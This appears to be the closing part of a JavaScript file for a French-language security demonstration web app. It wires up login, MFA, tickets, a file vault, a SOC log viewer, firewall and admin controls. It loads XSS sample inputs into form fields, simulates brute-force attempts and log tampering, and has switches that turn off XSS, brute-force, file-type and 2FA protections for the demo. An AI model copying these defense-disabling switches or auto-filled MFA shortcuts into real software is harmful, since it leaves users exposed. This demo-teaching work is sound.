    const on = (sel, ev, fn) => { const el = $(sel); if (el) el.addEventListener(ev, fn); };
    ['mousemove', 'keydown', 'click', 'touchstart', 'scroll'].forEach((ev) => document.addEventListener(ev, () => { if (!state.locked) state.last = Date.now(); }, { passive: true }));
    window.addEventListener('hashchange', navigate);
    on('#btnTheme', 'click', () => { const r = document.documentElement, n = r.getAttribute('data-theme') === 'dark' ? 'light' : 'dark'; r.setAttribute('data-theme', n); try { localStorage.setItem('cpui_theme', n); } catch (e) { /* ignore */ } if (state.route === 'soc') renderSocData(); });
    on('#btnSound', 'click', () => { state.soundOn = !state.soundOn; $('#btnSound').textContent = state.soundOn ? '🔔' : '🔕'; try { localStorage.setItem('cpui_sound', state.soundOn ? '1' : '0'); } catch (e) { /* ignore */ } if (state.soundOn) alertCritical(); });
    on('#btnLogout', 'click', () => endSession('Vous êtes déconnecté.', 'SESSION_END', 'Déconnexion volontaire'));
    on('#unlockForm', 'submit', onUnlock); on('#unlockLogout', 'click', () => endSession('Session fermée.', 'SESSION_END', 'Déconnexion depuis l\'écran de verrouillage'));
    // connexion
    on('#loginForm', 'submit', onLoginSubmit); on('#mfaForm', 'submit', onMfaSubmit);
    on('#mfaCancel', 'click', () => { state.pending = null; showMfa(false); });
    on('#loginCaptchaRefresh', 'click', () => refreshCaptcha('login')); on('#registerCaptchaRefresh', 'click', () => refreshCaptcha('register'));
    on('#fillAdmin', 'click', () => fillDemo(DEMO.admin)); on('#fillClient', 'click', () => fillDemo(DEMO.client));
    on('#fillCaptcha', 'click', () => { const c = captchas.login; if (c) $('#loginCaptchaA').value = c.ans; });
    on('#fillMfa', 'click', () => { if (!state.pending) return toast('Validez d\'abord email + mot de passe.', 'warn'); $('#mfaCode').value = S.totp(state.pending.user.totpSecret); });
    on('#juryNewIp', 'click', newIp); on('#juryBrute', 'click', simulateBrute); on('#juryUnlock', 'click', purgeLocks);
    on('#juryRepair', 'click', async () => { await ensureDefaultUsers(true); purgeLocks(); updateJury(); toast('Comptes démo réparés (mots de passe, rôles, signatures).', 'ok'); });
    // inscription
    on('#registerForm', 'submit', onRegisterSubmit); on('#regPassword', 'input', renderRegChecks); on('#regEmail', 'input', renderRegChecks);
    // tickets
    on('#ticketForm', 'submit', onTicketSubmit); on('#tkFilter', 'change', renderTickets);
    on('#tkExportJson', 'click', () => exportTickets('json')); on('#tkExportCsv', 'click', () => exportTickets('csv'));
    $$('[data-xss]').forEach((b) => b.addEventListener('click', () => { const x = XSS_SAMPLES[b.getAttribute('data-xss')]; $('#tkTitle').value = x[0]; $('#tkDesc').value = x[1]; }));
    on('#ticketList', 'click', (e) => { const b = e.target.closest('button[data-act]'); if (b) ticketAction(b.getAttribute('data-act'), b.getAttribute('data-id'), b); });
    on('#ticketList', 'change', (e) => { const s = e.target.closest('select[data-act]'); if (s) ticketAction('status', s.getAttribute('data-id'), s); });
    // coffre-fort
    on('#uploadForm', 'submit', (e) => { e.preventDefault(); if (checkCsrf(e.target)) handleUpload($('#vaultFile').files[0]); });
    $$('[data-testfile]').forEach((b) => b.addEventListener('click', () => handleUpload(makeTestFile(b.getAttribute('data-testfile')))));
    on('#vaultList', 'click', (e) => { const b = e.target.closest('button[data-act]'); if (b) vaultAction(b.getAttribute('data-act'), b.getAttribute('data-id')); });
    // tableau de bord
    on('#dashContent', 'click', (e) => { const b = e.target.closest('[data-act=reveal]'); if (b) { const el = $('#dashSecret'); const shown = el.getAttribute('data-shown') === '1'; el.textContent = shown ? '••••••••••••••••••••••••' : state.mySecret; el.setAttribute('data-shown', shown ? '0' : '1'); b.textContent = shown ? '👁 Afficher le secret' : '🙈 Masquer'; } });
    // conformité
    on('#btnExportMine', 'click', exportMine);
    on('#btnErase', 'click', async () => { if (await Modal.confirm({ title: '🗑 Droit à l\'oubli (art. 17 RGPD)', danger: true, requireText: 'EFFACER', confirmText: 'Effacer définitivement', message: 'Votre compte, vos tickets et vos fichiers chiffrés seront <b>définitivement supprimés</b>. Les journaux de sécurité sont conservés (intérêt légitime).' })) await eraseUser(state.session.user.id, true); });
    // SOC
    on('#btnAudit', 'click', auditChain); on('#btnTamper', 'click', tamperLog); on('#btnCsv', 'click', () => exportLogs('csv')); on('#btnJson', 'click', () => exportLogs('json'));
    on('#logSev', 'change', () => renderLogTable()); on('#logSearch', 'input', () => renderLogTable());
    on('#logBody', 'click', (e) => { const tr = e.target.closest('tr[data-log]'); if (tr) showLogDetail(tr.getAttribute('data-log')); });
    window.addEventListener('resize', () => { if (state.route === 'soc') renderSocData(); });
    // admin
    on('#masterToggle', 'change', async (e) => { for (const k of ['xss', 'bruteforce', 'magicbytes', 'twofa']) await setDefense(k, e.target.checked); renderAdmin(); });
    $$('[data-defense]').forEach((c) => c.addEventListener('change', async () => { await setDefense(c.getAttribute('data-defense'), c.checked); renderAdmin(); }));
    on('#soarEnabled', 'change', (e) => { if (!requireRole('ADMIN')) return; settings().soar.enabled = e.target.checked; saveSettings(); logEvent('ADMIN_ACTION', { msg: 'SOAR ' + (e.target.checked ? 'activé' : 'désactivé') }); });
    on('#soarQuarantine', 'change', (e) => { if (!requireRole('ADMIN')) return; settings().soar.quarantine = e.target.checked; saveSettings(); });
    on('#soarThreshold', 'change', (e) => { if (!requireRole('ADMIN')) return; settings().soar.threshold = Math.min(20, Math.max(2, parseInt(e.target.value, 10) || 5)); e.target.value = settings().soar.threshold; saveSettings(); });
    on('#btnBurst', 'click', simulateBurst); on('#btnFactory', 'click', factoryReset); on('#btnSelfTest', 'click', runSelfTest);
    on('#fwForm', 'submit', onFwAdd);
    on('#fwPolicy', 'change', async (e) => { if (!requireRole('ADMIN')) return; const fw = JSON.parse(JSON.stringify(settings().firewall)); fw.policy = e.target.value; if (!(await fwSave(fw, $('#fwMsg'), 'Politique par défaut : ' + fw.policy))) e.target.value = settings().firewall.policy; });
    on('#fwTestForm', 'submit', (e) => {
      e.preventDefault(); const ip = $('#ftIp').value.trim(), port = parseInt($('#ftPort').value, 10), out = $('#ftOut');
      if (N.ipToInt(ip) === null || !(port >= 0 && port <= 65535)) { out.innerHTML = '<div class="alert alert-bad">IP ou port invalide.</div>'; return; }
      const r = evalFirewall(ip, port, $('#ftProto').value);
      out.innerHTML = '<div class="alert ' + (r.action === 'ALLOW' ? 'alert-ok' : 'alert-bad') + '">' + esc(ip) + ' → ' + port + '/' + esc($('#ftProto').value) + ' : <b>' + r.action + '</b> — ' + (r.rule ? 'règle « ' + esc(r.rule.desc) + ' »' : 'politique par défaut') + '</div>';
    });
    ['#blBody', '#fwBody', '#userBody'].forEach((sel) => on(sel, 'click', (e) => { const b = e.target.closest('button[data-act]'); if (b) adminAction(b.getAttribute('data-act'), b); }));
    on('#fwBody', 'change', (e) => { const c = e.target.closest('input[data-act]'); if (c) adminAction(c.getAttribute('data-act'), c); });
    // CSP : toute violation est un indicateur de compromission (SIEM)
    let lastCsp = 0;
    document.addEventListener('securitypolicyviolation', (e) => {
      if (/extension/.test((e.sourceFile || '') + (e.blockedURI || ''))) return;
      const n = Date.now(); if (n - lastCsp < 1000) return; lastCsp = n;
      logEvent('CSP_VIOLATION', { msg: 'La CSP a bloqué : ' + e.violatedDirective + ' (' + String(e.blockedURI || 'inline').slice(0, 60) + ')' });
      toast('🛡️ La CSP du navigateur a bloqué une ressource ou un script non autorisé.', 'warn');
    });
  }

  /* ------------------------------------------------------------------ */
  /* Démarrage                                                          */
  /* ------------------------------------------------------------------ */
  async function boot() {
    try {
      try { const th = localStorage.getItem('cpui_theme'); if (th) document.documentElement.setAttribute('data-theme', th); state.soundOn = localStorage.getItem('cpui_sound') !== '0'; } catch (e) { /* ignore */ }
      $('#btnSound').textContent = state.soundOn ? '🔔' : '🔕';
      initIp(); bindUI(); N.mountTools();
      $$('form[data-csrf]').forEach(rotateCsrf);
      await initDB(false);                       // création GARANTIE des comptes admin@ et client@
      updateChips(); updateBanners(); await checkTransport();
      $('#boot').classList.add('hidden');
      setInterval(tick, 1000);
      if (!location.hash) location.hash = '#/login'; else navigate();
    } catch (err) {
      console.error('Échec d\'initialisation', err);
      $('#bootMsg').innerHTML = '';
      const p = document.createElement('p'); p.textContent = 'Erreur d\'initialisation : ' + (err && err.message ? err.message : err); p.style.color = 'var(--critical)';
      const b = document.createElement('button'); b.className = 'btn btn-primary'; b.textContent = 'Purger le stockage local et recharger';
      b.addEventListener('click', () => { Store.purge(); location.reload(); });
      $('#bootMsg').appendChild(p); $('#bootMsg').appendChild(b); $('.spinner', $('#boot')).classList.add('hidden');
    }
  }
  document.addEventListener('DOMContentLoaded', boot);
})();
